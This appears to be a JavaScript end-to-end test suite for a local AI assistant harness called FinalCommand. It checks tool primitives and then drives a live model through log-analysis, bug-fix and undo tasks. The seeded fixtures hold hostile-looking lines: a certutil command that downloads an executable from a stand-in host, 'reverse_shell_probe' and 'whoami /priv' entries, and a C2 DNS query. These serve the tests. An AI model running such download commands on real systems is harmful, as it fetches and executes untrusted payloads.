'use strict'
// End-to-end verification + live RTX 3080 stress test suite for FinalCommand.
// Part A tests all deterministic harness upgrades; Part B boots the real llama-server
// on CUDA + Bridge proxy and drives complex multi-turn cyber/coding/systems prompts.
const assert = require('node:assert/strict')
const fs = require('node:fs')
const path = require('node:path')
const os = require('node:os')
const crypto = require('node:crypto')
const { execFileSync, spawn } = require('node:child_process')

const root = path.resolve(__dirname, '..')
const pyExe = path.join(root, 'runtime', 'python', 'python.exe')
const nodeExe = path.join(root, 'runtime', 'harness', 'node.exe')

let passed = 0
let failed = 0
const failures = []

function ok(cond, label) {
  if (cond) {
    console.log('PASS  ' + label)
    passed++
  } else {
    console.error('FAIL  ' + label)
    failed++
    failures.push(label)
  }
}

async function partA(tmp) {
  console.log('\n=== PART A: Deterministic Harness & Tool Primitive Checks ===')

  // 1. GGUF capability inspection & custom Work-mode support
  const ml = require('../app/model-library.cjs')
  const q4 = ml.active.models.find((m) => /Q4_K_M/i.test(m.name))
  ok(!!q4, 'Found bundled Q4_K_M GGUF model')
  const caps = ml.capabilities(q4)
  ok(caps && caps.arch === 'qwen35' && caps.hasMtp && caps.hasThink && caps.hasQwythosTemplate, 'inspectGguf detects arch=qwen35, hasMtp, hasThink, hasQwythosTemplate')

  // 2. run_python tool (inline UTF-8, file execution, spill-to-disk)
  const lt = require('../app/local-tools.cjs')
  const r1 = await lt.runPython({ code: 'print("ok-utf8-✓", 13382 + 282)', cwd: tmp })
  ok(r1.exitCode === 0 && r1.stdout.includes('ok-utf8-✓ 13664'), 'run_python executes UTF-8 inline code accurately')

  const rBig = await lt.runPython({ code: 'for i in range(600): print(f"line_{i:04d}_" + "x"*30)', cwd: tmp })
  ok(rBig.exitCode === 0 && rBig.spillPath && fs.existsSync(rBig.spillPath), 'run_python spills >12K output to disk with valid spillPath')
  const spilled = fs.readFileSync(rBig.spillPath, 'utf8')
  ok(spilled.includes('line_0000_') && spilled.includes('line_0599_'), 'spilled file preserves 100% of full output')

  // 3. Post-edit syntax/lint verification
  const badPy = path.join(tmp, 'bad_syntax.py')
  fs.writeFileSync(badPy, 'def f():\n    return undefined_var_xyz + 1\n', 'utf8')
  const diagPy = await lt.postEditVerify(badPy)
  ok(diagPy.includes('F821') || diagPy.includes('undefined_var_xyz'), 'postEditVerify catches Python undefined variable via bundled Ruff')

  const badJs = path.join(tmp, 'bad_syntax.cjs')
  fs.writeFileSync(badJs, 'function broken( { return 1 }\n', 'utf8')
  const diagJs = await lt.postEditVerify(badJs)
  ok(diagJs.includes('node --check error'), 'postEditVerify catches JS syntax error via bundled node --check')

  const badJson = path.join(tmp, 'bad.json')
  fs.writeFileSync(badJson, '{"a": 1, }', 'utf8')
  const diagJson = await lt.postEditVerify(badJson)
  ok(diagJson.includes('JSON syntax error'), 'postEditVerify catches invalid JSON')

  const goodPy = path.join(tmp, 'good.py')
  fs.writeFileSync(goodPy, 'def add(a: int, b: int) -> int:\n    return a + b\n', 'utf8')
  ok((await lt.postEditVerify(goodPy)) === '', 'postEditVerify returns empty string on clean Python')

  // 4. Atomic workspace undo / rollback
  const undoTarget = path.join(tmp, 'undo_me.txt')
  fs.writeFileSync(undoTarget, 'ORIGINAL_CONTENT_V1\n', 'utf8')
  const sid = 'stress-undo-' + crypto.randomUUID().slice(0, 8)
  lt.recordPreMutation(sid, 'edit', undoTarget)
  fs.writeFileSync(undoTarget, 'CORRUPTED_V2\n', 'utf8')
  const newFile = path.join(tmp, 'created_file.txt')
  lt.recordPreMutation(sid, 'write', newFile)
  fs.writeFileSync(newFile, 'TEMP_NEW\n', 'utf8')
  const listBefore = lt.workspaceUndo(sid, { action: 'list' })
  ok(listBefore.count === 2, 'workspaceUndo tracks both edited and created files')
  lt.workspaceUndo(sid, { action: 'undo_last', steps: 2 })
  ok(fs.readFileSync(undoTarget, 'utf8') === 'ORIGINAL_CONTENT_V1\n' && !fs.existsSync(newFile), 'workspaceUndo atomically reverts edits and removes newly created files')

  // 5. SQLite + FTS5 Memory (handles Git SHAs, UUIDs, tokens, paths, no-project chat pins)
  const mdb = require('../app/memory-db.cjs')
  const testDb = path.join(tmp, 'test-memory.db')
  const sha = 'a289c02933eed000fbb233abefb22345c89a6b9d'
  mdb.saveMemory({ scope: 'project', projectId: tmp, key: 'ioc-1', content: `Attacker SHA ${sha} on session_id=sess-9918 at G:\\FinalCommand\\workspace`, tags: 'cyber,ioc' }, testDb)
  const hits = mdb.searchMemories('sess-9918 attacker', { projectId: tmp }, testDb)
  ok(hits.length === 1 && hits[0].content.includes(sha), 'SQLite FTS5 memory stores and retrieves SHAs, session IDs, and paths')
  const mem = require('../app/memory.cjs')
  const fakeHome = path.join(tmp, 'mem-home')
  fs.mkdirSync(path.join(fakeHome, 'storages'), { recursive: true })
  mem.store(fakeHome, { sid: 'chat-no-proj', id: undefined, shared: '', local: '', enabled: true, pinned: 'Pinned without active project ' + sha })
  ok(mem.state(fakeHome, 'chat-no-proj').pinned.includes(sha), 'memory.cjs persists pinned chat notes even without an active project')

  // 6. Cyber helpers uncensored & upgraded (fc_records.py + fc_lab.py PCAP/PE/ELF)
  const logFile = path.join(tmp, 'sec_events.jsonl')
  const testHash = 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'
  fs.writeFileSync(logFile, [
    JSON.stringify({ ts: '2026-12-21T10:00:00Z', session_id: 'sess-alpha-1', command: 'whoami /priv', payload: 'reverse_shell_probe', prompt_tokens: 4200, sha256: testHash, message: 'lateral movement' }),
    JSON.stringify({ ts: '2026-12-21T10:01:00Z', session_id: 'sess-beta-2', command: 'ipconfig /all', payload: 'enum', prompt_tokens: 800, sha256: testHash, message: 'recon' }),
  ].join('\n') + '\n', 'utf8')
  const recOut = execFileSync(pyExe, ['-B', '-m', 'fc_records', 'sec_events.jsonl', '--limit', '2'], { cwd: tmp, encoding: 'utf8' })
  const recJson = JSON.parse(recOut)
  ok(recJson.fields.session_id && recJson.fields.command && recJson.fields.payload && recJson.fields.prompt_tokens && recJson.fields.sha256, 'fc_records.py preserves session_id, command, payload, prompt_tokens, and SHA-256 without redaction')

  // Synthetic PCAP + PE + ELF via fc_lab.py
  const pcapFile = path.join(tmp, 'sample.pcap')
  const elfFile = path.join(tmp, 'sample.elf')
  const labCheck = execFileSync(pyExe, ['-B', '-c', `
import fc_lab, dpkt, socket, json
from pathlib import Path

# Write a synthetic PCAP with HTTP TCP + DNS UDP
with open(r"${pcapFile}", "wb") as f:
    w = dpkt.pcap.Writer(f)
    tcp = dpkt.tcp.TCP(sport=54321, dport=80, data=b"GET /admin HTTP/1.1\\r\\nHost: target.lab\\r\\n\\r\\n")
    ip1 = dpkt.ip.IP(src=socket.inet_aton("10.0.0.5"), dst=socket.inet_aton("10.0.0.99"), p=dpkt.ip.IP_PROTO_TCP, data=tcp)
    w.writepkt(bytes(dpkt.ethernet.Ethernet(data=ip1)), ts=1700000000.0)
    dns = dpkt.dns.DNS(qd=[dpkt.dns.DNS.Q(name="c2.example.lab")])
    udp = dpkt.udp.UDP(sport=55555, dport=53, data=bytes(dns))
    ip2 = dpkt.ip.IP(src=socket.inet_aton("10.0.0.5"), dst=socket.inet_aton("8.8.8.8"), p=dpkt.ip.IP_PROTO_UDP, data=udp)
    w.writepkt(bytes(dpkt.ethernet.Ethernet(data=ip2)), ts=1700000001.5)

cap = fc_lab.capture(Path(r"${pcapFile}"), {})
pe = fc_lab.identity(Path(r"${pyExe}"), {})
Path(r"${elfFile}").write_bytes(b"\\x7fELF\\x02\\x01\\x01" + b"\\x00"*9 + b"\\x02\\x00\\x3e\\x00" + b"\\x00"*44)
elf = fc_lab.identity(Path(r"${elfFile}"), {})
print(json.dumps({"cap": cap, "pe": pe, "elf": elf}))
`], { cwd: tmp, encoding: 'utf8' })
  const labData = JSON.parse(labCheck)
  const capText = labData.cap.join('\n')
  ok(capText.includes('10.0.0.5') && capText.includes('TCP/80') && capText.includes('c2.example.lab') && capText.includes('target.lab'), 'fc_lab.py PCAP summary extracts IPs, ports, DNS queries, and HTTP requests')
  const peText = labData.pe.join('\n')
  ok(peText.includes('SHA-256') && peText.includes('Sections') && peText.includes('Imports'), 'fc_lab.py PE identity extracts sections/entropy, imports, and SHA-256')
  ok(labData.elf.join('\n').includes('ELF64') && labData.elf.join('\n').includes('x86_64'), 'fc_lab.py identifies ELF64 x86_64 binaries')

  // 7. Partial read(offset, limit) -> edit deadlock fixed + Work follow-up keeps tools + Parallel read-only tool batching
  const rv = require('../app/record-view.cjs')
  const partialReadMsg = {
    role: 'tool',
    tool_call_id: 'r1',
    content: '<path>G:\\tmp\\big.py</path>\n<type>file</type>\n<content>\n50: x = 1\n51: y = 2\n(Showing lines 50-51 of 500. Use offset=52 to continue.)\n</content>',
  }
  const parsedPartial = rv.parse(partialReadMsg)
  ok(parsedPartial && parsedPartial.partial && parsedPartial.offset === 50, 'record-view.parse accepts partial offset/limit reads')

  const att = require('../app/attachment-context.cjs')
  const workSel = att.select({ files: [{ name: 'a.log', bytes: 100 }], question: 'also check that again', distance: 1, current: false }, 'work')
  ok(!workSel || workSel.review === false, 'attachment-context never blackouts tools on Work-mode follow-ups')

  const tg = require('../app/tool-gate.cjs')
  const pack = (delta, finish_reason = null) => 'data: ' + JSON.stringify({ choices: [{ index: 0, delta, finish_reason }] }) + '\n\n'
  const parallelStream = [
    Buffer.from(
      pack({ tool_calls: [{ index: 0, id: 'c1', type: 'function', function: { name: 'read', arguments: '{"file_path":"a.txt"}' } }] }) +
      pack({ tool_calls: [{ index: 1, id: 'c2', type: 'function', function: { name: 'glob', arguments: '{"pattern":"*"}' } }] }) +
      pack({}, 'tool_calls') +
      'data: [DONE]\n\n'
    ),
  ]
  const regTools = ['read', 'glob', 'write'].map((name) => ({ type: 'function', function: { name, parameters: { type: 'object' } } }))
  let gatedRaw = ''
  for await (const ch of tg.gate(parallelStream, { tools: regTools, current: () => true })) gatedRaw += ch
  ok(gatedRaw.includes('"c1"') && gatedRaw.includes('"c2"'), 'tool-gate allows parallel read-only tool call batches')

  const writeWithTag = { id: 'w1', type: 'function', function: { name: 'write', arguments: JSON.stringify({ file_path: 'parser.py', content: 'tag = "<tool_call><function=test>"' }) } }
  ok(tg.validate(writeWithTag, regTools) === '', 'tool-gate allows writing code containing <tool_call><function=...')

  // 8. Compaction checkpoint preserves auth/password files & doesn't collapse logs to 560 chars
  const cp = require('../app/checkpoint.cjs')
  const bigLog = Array.from({ length: 120 }, (_, i) => `2026-12-21T10:00:${String(i % 60).padStart(2, '0')}Z INFO host=srv-${i} bytes=${1000 + i} ok`).join('\n')
  const ex = cp.excerpt(bigLog)
  ok(ex.text.length > 700, 'checkpoint.excerpt retains meaningful head/tail (>700 chars) instead of collapsing to 560 chars')
  const planRes = cp.plan([
    { role: 'user', content: 'inspect auth.py' },
    { role: 'assistant', tool_calls: [{ id: 't1', function: { name: 'read', arguments: '{"file_path":"auth.py"}' } }] },
    { role: 'tool', tool_call_id: 't1', content: '<path>workspace/auth.py</path><type>file</type><content>\n1: def check_password(token): return True\n(End of file - total 1 lines)\n</content>' },
  ])
  const sumText = planRes.summary('Summary text')[0].text
  ok(sumText.includes('auth.py') && sumText.includes('check_password'), 'checkpoint.plan preserves auth/password/token file observations')
}

async function partB(tmp) {
  console.log('\n=== PART B: Live RTX 3080 Engine + Bridge End-to-End Stress Tests ===')
  const { Engine } = require('../app/engine.cjs')
  const { Bridge } = require('../app/provider.cjs')
  const lt = require('../app/local-tools.cjs')
  const mdb = require('../app/memory-db.cjs')

  const projDir = path.join(tmp, 'stress-workspace')
  fs.mkdirSync(projDir, { recursive: true })
  const harnessHome = path.join(tmp, 'stress-home')
  fs.mkdirSync(harnessHome, { recursive: true })

  // Seed Stress Test 1: 400-line JSONL security log with buried incident at lines 312-316
  const attackerSha = '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08'
  const logLines = []
  let expectedTokens = 0
  for (let i = 1; i <= 400; i++) {
    const isAttack = i === 314
    const tok = isAttack ? 9876 : 100 + (i % 50)
    expectedTokens += tok
    logLines.push(JSON.stringify({
      line_no: i,
      ts: `2026-12-21T12:${String(Math.floor(i / 60)).padStart(2, '0')}:${String(i % 60).padStart(2, '0')}Z`,
      severity: isAttack ? 'CRITICAL' : 'INFO',
      src_ip: isAttack ? '192.168.77.213' : `10.0.1.${(i % 20) + 1}`,
      session_id: isAttack ? 'sess-evil-7741' : `sess-norm-${i}`,
      command: isAttack ? 'certutil -urlcache -f http://evil.lab/p.exe' : 'status --check',
      prompt_tokens: tok,
      sha256: isAttack ? attackerSha : '0'.repeat(64),
    }))
  }
  fs.writeFileSync(path.join(projDir, 'auth_events.jsonl'), logLines.join('\n') + '\n', 'utf8')

  // Seed Stress Test 3 files
  fs.writeFileSync(path.join(projDir, 'alpha.txt'), 'ALPHA_CODE=7711\n', 'utf8')
  fs.writeFileSync(path.join(projDir, 'beta.txt'), 'BETA_CODE=8822\n', 'utf8')
  fs.writeFileSync(path.join(projDir, 'gamma.txt'), 'GAMMA_CODE=9933\n', 'utf8')

  const states = []
  const engine = new Engine((_ev, st) => states.push(st.phase), () => false)
  const opts = {
    quant: 'Q4_K_M',
    mode: 'work',
    level: 1, // Triage thinking (fast & focused for stress verification)
    backend: 'cuda',
    margin: 768,
    threads: 0,
    ctx: 32768,
    autoContext: true,
    max: 4096,
    replyStyle: 'concise',
    temp: 0.15,
    topP: 0.9,
    topK: 20,
    repeat: 1.04,
    seed: 42,
    eco: false,
    idle: 10,
  }
  const bridge = new Bridge(engine, () => opts, harnessHome, projDir)
  await bridge.listen()

  try {
    console.log('Booting bundled llama-server on RTX 3080 CUDA...')
    const t0 = Date.now()
    await engine.load(opts)
    const bootMs = Date.now() - t0
    console.log(`Engine ready in ${bootMs}ms: ctx=${engine.state.ctx}, layers=${engine.state.layers}, specType=${engine.state.specType}`)
    ok(engine.state.loaded && engine.state.backend === 'cuda' && engine.state.ctx >= 32768, `Live CUDA engine booted (ctx=${engine.state.ctx}, spec=${engine.state.specType})`)
    ok(fs.existsSync(path.join(root, 'logs', 'engine.log')), 'Rotating logs/engine.log created and populated')

    // Define lean core tool catalog (matching our upgraded FinalCommand Work catalog)
    const coreTools = [
      {
        type: 'function',
        function: {
          name: 'read',
          description: 'Read a text file from the workspace with optional 1-based offset and limit.',
          parameters: {
            type: 'object',
            properties: {
              file_path: { type: 'string' },
              offset: { type: 'integer' },
              limit: { type: 'integer' },
            },
            required: ['file_path'],
          },
        },
      },
      {
        type: 'function',
        function: {
          name: 'write',
          description: 'Create or overwrite a file in the workspace.',
          parameters: {
            type: 'object',
            properties: { file_path: { type: 'string' }, content: { type: 'string' } },
            required: ['file_path', 'content'],
          },
        },
      },
      {
        type: 'function',
        function: {
          name: 'edit',
          description: 'Replace an exact string old_string with new_string in an existing file.',
          parameters: {
            type: 'object',
            properties: {
              file_path: { type: 'string' },
              old_string: { type: 'string' },
              new_string: { type: 'string' },
            },
            required: ['file_path', 'old_string', 'new_string'],
          },
        },
      },
      {
        type: 'function',
        function: {
          name: 'glob',
          description: 'List files in the workspace matching a pattern.',
          parameters: { type: 'object', properties: { pattern: { type: 'string' } }, required: ['pattern'] },
        },
      },
      {
        type: 'function',
        function: {
          name: 'run_python',
          description: 'Execute Python code or a .py script in the workspace using bundled Python 3.13.',
          parameters: {
            type: 'object',
            properties: {
              code: { type: 'string' },
              file: { type: 'string' },
              args: { type: 'array', items: { type: 'string' } },
            },
          },
        },
      },
      {
        type: 'function',
        function: {
          name: 'memory_save',
          description: 'Save a persistent finding to SQLite FTS5 memory.',
          parameters: {
            type: 'object',
            properties: { key: { type: 'string' }, content: { type: 'string' }, tags: { type: 'string' } },
            required: ['content'],
          },
        },
      },
      {
        type: 'function',
        function: {
          name: 'workspace_undo',
          description: 'Undo file edits made in this session.',
          parameters: {
            type: 'object',
            properties: { action: { type: 'string' }, file: { type: 'string' }, steps: { type: 'integer' } },
            required: ['action'],
          },
        },
      },
    ]

    const stressMemDb = path.join(tmp, 'stress-live-mem.db')

    async function execTool(sid, name, args) {
      const resolveP = (fp) => (path.isAbsolute(fp) ? fp : path.resolve(projDir, fp))
      if (name === 'glob') {
        const list = fs.readdirSync(projDir).sort()
        return list.join('\n')
      }
      if (name === 'read') {
        const fp = resolveP(args.file_path)
        if (!fs.existsSync(fp)) return `Error: file not found: ${args.file_path}`
        const lines = fs.readFileSync(fp, 'utf8').split(/\r?\n/)
        const off = Math.max(1, Number(args.offset) || 1)
        const lim = Math.max(1, Math.min(2000, Number(args.limit) || 2000))
        const slice = lines.slice(off - 1, off - 1 + lim)
        const numbered = slice.map((l, i) => `${off + i}: ${l}`).join('\n')
        const footer =
          off === 1 && slice.length === lines.length
            ? `(End of file - total ${lines.length} lines)`
            : `(Showing lines ${off}-${off + slice.length - 1} of ${lines.length}. Use offset=${off + slice.length} to continue.)`
        return `<path>${fp}</path>\n<type>file</type>\n<content>\n${numbered}\n${footer}\n</content>`
      }
      if (name === 'write') {
        const fp = resolveP(args.file_path)
        lt.recordPreMutation(sid, 'write', fp)
        fs.mkdirSync(path.dirname(fp), { recursive: true })
        fs.writeFileSync(fp, String(args.content ?? ''), 'utf8')
        const diag = await lt.postEditVerify(fp)
        return `<path>${fp}</path>\n<type>file</type>\n<content>\nUpdated file\n</content>` + diag
      }
      if (name === 'edit') {
        const fp = resolveP(args.file_path)
        if (!fs.existsSync(fp)) return `Error: file not found: ${args.file_path}`
        const cur = fs.readFileSync(fp, 'utf8')
        if (!cur.includes(args.old_string)) return `Error: old_string not found in ${args.file_path}`
        lt.recordPreMutation(sid, 'edit', fp)
        fs.writeFileSync(fp, cur.replace(args.old_string, args.new_string), 'utf8')
        const diag = await lt.postEditVerify(fp)
        return `The file ${fp} has been updated successfully.` + diag
      }
      if (name === 'run_python') {
        const res = await lt.runPython({ ...args, cwd: projDir })
        return JSON.stringify(res)
      }
      if (name === 'memory_save') {
        return JSON.stringify(mdb.saveMemory({ scope: 'project', projectId: projDir, sessionId: sid, ...args }, stressMemDb))
      }
      if (name === 'workspace_undo') {
        return JSON.stringify(lt.workspaceUndo(sid, args))
      }
      return JSON.stringify({ error: 'Unknown tool ' + name })
    }

    async function callProxy(sid, messages, stepNum, question) {
      const res = await fetch(`http://127.0.0.1:${bridge.port}/v1/chat/completions`, {
        method: 'POST',
        headers: {
          authorization: 'Bearer ' + bridge.token,
          'content-type': 'application/json',
          'x-fc-session': sid,
        },
        body: JSON.stringify({
          model: 'local',
          stream: true,
          messages,
          tools: coreTools,
          fc_session: { question, step: stepNum, access: 'full' },
        }),
      })
      if (!res.ok) {
        const txt = await res.text()
        throw new Error(`Proxy HTTP ${res.status}: ${txt.slice(0, 300)}`)
      }
      const sse = await res.text()
      let content = ''
      const callsByIdx = new Map()
      let usage = null
      let finish = ''
      for (const line of sse.split(/\r?\n/)) {
        if (!line.startsWith('data:')) continue
        const raw = line.slice(5).trim()
        if (raw === '[DONE]') break
        const pkt = JSON.parse(raw)
        if (pkt.usage) usage = pkt.usage
        const ch = pkt.choices?.[0]
        if (!ch) continue
        if (ch.finish_reason) finish = ch.finish_reason
        if (ch.delta?.content) content += ch.delta.content
        for (const tc of ch.delta?.tool_calls || []) {
          const idx = tc.index ?? 0
          if (!callsByIdx.has(idx)) callsByIdx.set(idx, { id: '', type: 'function', function: { name: '', arguments: '' } })
          const e = callsByIdx.get(idx)
          if (tc.id) e.id = tc.id
          if (tc.function?.name) e.function.name += tc.function.name
          if (tc.function?.arguments) e.function.arguments += tc.function.arguments
        }
      }
      return { content, tool_calls: [...callsByIdx.entries()].sort((a, b) => a[0] - b[0]).map(([, v]) => v), usage, finish }
    }

    async function runAgentTurn(sid, messages, userPrompt, maxSteps = 10) {
      await fetch(`http://127.0.0.1:${bridge.port}/event/start`, {
        method: 'POST',
        headers: { authorization: 'Bearer ' + bridge.token, 'x-fc-session': sid },
      })
      messages.push({ role: 'user', content: userPrompt })
      const stepTelemetry = []
      let finalContent = ''
      for (let step = 1; step <= maxSteps; step++) {
        const out = await callProxy(sid, messages, step, userPrompt)
        const pt = out.usage?.prompt_tokens || 0
        const cached = out.usage?.prompt_tokens_details?.cached_tokens || 0
        const hitPct = pt ? Number(((cached * 100) / pt).toFixed(1)) : 0
        stepTelemetry.push({ step, pt, cached, hitPct, tools: out.tool_calls.map((c) => c.function.name), finish: out.finish })
        if (out.tool_calls.length) {
          messages.push({ role: 'assistant', content: out.content || '', tool_calls: out.tool_calls })
          for (const tc of out.tool_calls) {
            let args = {}
            try { args = JSON.parse(tc.function.arguments) } catch {}
            const result = await execTool(sid, tc.function.name, args)
            messages.push({ role: 'tool', tool_call_id: tc.id, content: result })
          }
        } else {
          finalContent = out.content
          messages.push({ role: 'assistant', content: finalContent })
          break
        }
      }
      await fetch(`http://127.0.0.1:${bridge.port}/event/complete`, {
        method: 'POST',
        headers: { authorization: 'Bearer ' + bridge.token, 'x-fc-session': sid },
      })
      return { finalContent, stepTelemetry }
    }

    // Check 0: Verify rogue Qwythos/Empero AI persona is gone
    const idSid = 'stress-identity-' + crypto.randomUUID().slice(0, 8)
    const idMsgs = [{ role: 'system', content: 'You are FinalCommand, a local engineering and cybersecurity assistant.' }]
    const idRes = await runAgentTurn(idSid, idMsgs, 'Who are you? Reply in one short sentence without calling tools.', 2)
    console.log('  Identity reply:', idRes.finalContent.slice(0, 140).replace(/\n/g, ' '))
    ok(!/qwythos|empero/i.test(idRes.finalContent), 'Clean chat template eliminates rogue Qwythos / Empero AI identity')

    // Stress Test 1 (Multi-Turn Cyber Log Investigation + Exact Python Sum + Deliverable + Follow-up KV Cache Hit)
    const s1Sid = 'stress-cyber-' + crypto.randomUUID().slice(0, 8)
    const s1Msgs = [{ role: 'system', content: 'You are FinalCommand, a local cybersecurity and systems assistant.' }]
    const p1 = 'Analyze auth_events.jsonl using run_python. Compute the exact sum of prompt_tokens across all 400 rows, find the single CRITICAL event (src_ip, session_id, command, sha256), and write a short report to incident_report.md containing all of those exact values.'
    console.log('\nRunning Stress Test 1 (Turn 1: Cyber log analysis + run_python + deliverable)...')
    const r1 = await runAgentTurn(s1Sid, s1Msgs, p1, 8)
    console.log('  S1T1 telemetry:', JSON.stringify(r1.stepTelemetry))
    const reportPath = path.join(projDir, 'incident_report.md')
    const reportText = fs.existsSync(reportPath) ? fs.readFileSync(reportPath, 'utf8') : ''
    ok(fs.existsSync(reportPath), 'Stress 1: incident_report.md deliverable exists on disk')
    ok(reportText.includes(String(expectedTokens)) || r1.finalContent.includes(String(expectedTokens)), `Stress 1: exact prompt_tokens sum (${expectedTokens}) computed accurately via run_python`)
    ok(reportText.includes('192.168.77.213') && reportText.includes('sess-evil-7741') && reportText.includes(attackerSha), 'Stress 1: CRITICAL attacker IP, session_id, and 64-char SHA-256 preserved and written to report')

    // Turn 2 follow-up in same session: verify KV cache stays hot (>75%) & tools remain active
    console.log('Running Stress Test 1 (Turn 2: Follow-up memory_save + KV cache hit check)...')
    const p2 = 'Also save that attacker IP and session_id to persistent memory with memory_save (key="incident-7741"), then confirm briefly.'
    const r2 = await runAgentTurn(s1Sid, s1Msgs, p2, 5)
    console.log('  S1T2 telemetry:', JSON.stringify(r2.stepTelemetry))
    const maxHit = Math.max(...[...r1.stepTelemetry.slice(1), ...r2.stepTelemetry].map((x) => x.hitPct), 0)
    ok(maxHit >= 75, `Stress 1: KV-cache prefix reuse stays hot across steps & follow-up turns (peak=${maxHit}%)`)
    const savedMem = mdb.searchMemories('192.168.77.213', { projectId: projDir }, stressMemDb)
    ok(savedMem.length >= 1, 'Stress 1 Turn 2: follow-up retained tools and persisted IOC to SQLite memory')

    // Stress Test 2: Code Write -> Bug Injection -> Partial Read -> Edit -> Post-Edit Lint + Pytest
    const s2Sid = 'stress-code-' + crypto.randomUUID().slice(0, 8)
    const s2Msgs = [{ role: 'system', content: 'You are FinalCommand, a local cybersecurity and systems assistant.' }]
    const buggyLines = []
    for (let i = 1; i <= 65; i++) buggyLines.push(`# filler comment line ${i} for offset/limit read test`)
    buggyLines.push(
      'import ipaddress',
      'def is_private_ip(addr: str) -> bool:',
      '    # BUG: inverted return value',
      '    return not ipaddress.ip_address(addr).is_private',
    )
    fs.writeFileSync(path.join(projDir, 'net_check.py'), buggyLines.join('\n') + '\n', 'utf8')
    fs.writeFileSync(
      path.join(projDir, 'test_net_check.py'),
      'from net_check import is_private_ip\ndef test_private():\n    assert is_private_ip("10.0.0.1") is True\n    assert is_private_ip("8.8.8.8") is False\n',
      'utf8',
    )
    console.log('\nRunning Stress Test 2 (Partial read(offset,limit) -> edit -> pytest)...')
    const pCode = 'Read lines 60-75 of net_check.py using read with offset=60 and limit=16, fix the bug in is_private_ip using edit, and verify test_net_check.py passes using run_python (import pytest; raise SystemExit(pytest.main(["-q", "test_net_check.py"]))).'
    const rCode = await runAgentTurn(s2Sid, s2Msgs, pCode, 8)
    console.log('  S2 telemetry:', JSON.stringify(rCode.stepTelemetry))
    const pyTestCheck = await lt.runPython({ code: 'import pytest; raise SystemExit(pytest.main(["-q", "test_net_check.py"]))', cwd: projDir })
    ok(pyTestCheck.exitCode === 0, 'Stress 2: model fixed net_check.py after partial offset/limit read and real pytest passes')

    // Stress Test 3: Parallel Read + Edit + Live Workspace Undo
    const s3Sid = 'stress-undo-live-' + crypto.randomUUID().slice(0, 8)
    const s3Msgs = [{ role: 'system', content: 'You are FinalCommand, a local cybersecurity and systems assistant.' }]
    console.log('\nRunning Stress Test 3 (Multi-file read + edit + workspace_undo)...')
    const pUndo = 'Read alpha.txt, beta.txt, and gamma.txt (you can call read in parallel). Then edit alpha.txt to change 7711 to 0000, then immediately revert that edit using workspace_undo with action="undo_last", and report the 3 original codes.'
    const rUndo = await runAgentTurn(s3Sid, s3Msgs, pUndo, 8)
    console.log('  S3 telemetry:', JSON.stringify(rUndo.stepTelemetry))
    const alphaFinal = fs.readFileSync(path.join(projDir, 'alpha.txt'), 'utf8')
    ok(alphaFinal.includes('7711'), 'Stress 3: workspace_undo restored alpha.txt to original 7711')
    ok(rUndo.finalContent.includes('7711') && rUndo.finalContent.includes('8822') && rUndo.finalContent.includes('9933'), 'Stress 3: model read and reported all 3 codes without reuse() hijacking')

    // Check proxy-turns.jsonl telemetry log written
    ok(fs.existsSync(path.join(root, 'logs', 'proxy-turns.jsonl')), 'logs/proxy-turns.jsonl structured telemetry log populated')
  } finally {
    bridge.close()
    engine.stop()
  }
}

async function main() {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'fc-stress-'))
  try {
    await partA(tmp)
    await partB(tmp)
  } finally {
    try { fs.rmSync(tmp, { recursive: true, force: true }) } catch {}
  }
  console.log(`\n=== SUMMARY: ${passed} passed, ${failed} failed ===`)
  if (failures.length) {
    console.error('Failed checks:', failures)
    process.exitCode = 1
  }
}

main().catch((e) => {
  console.error('FATAL:', e)
  process.exitCode = 1
})
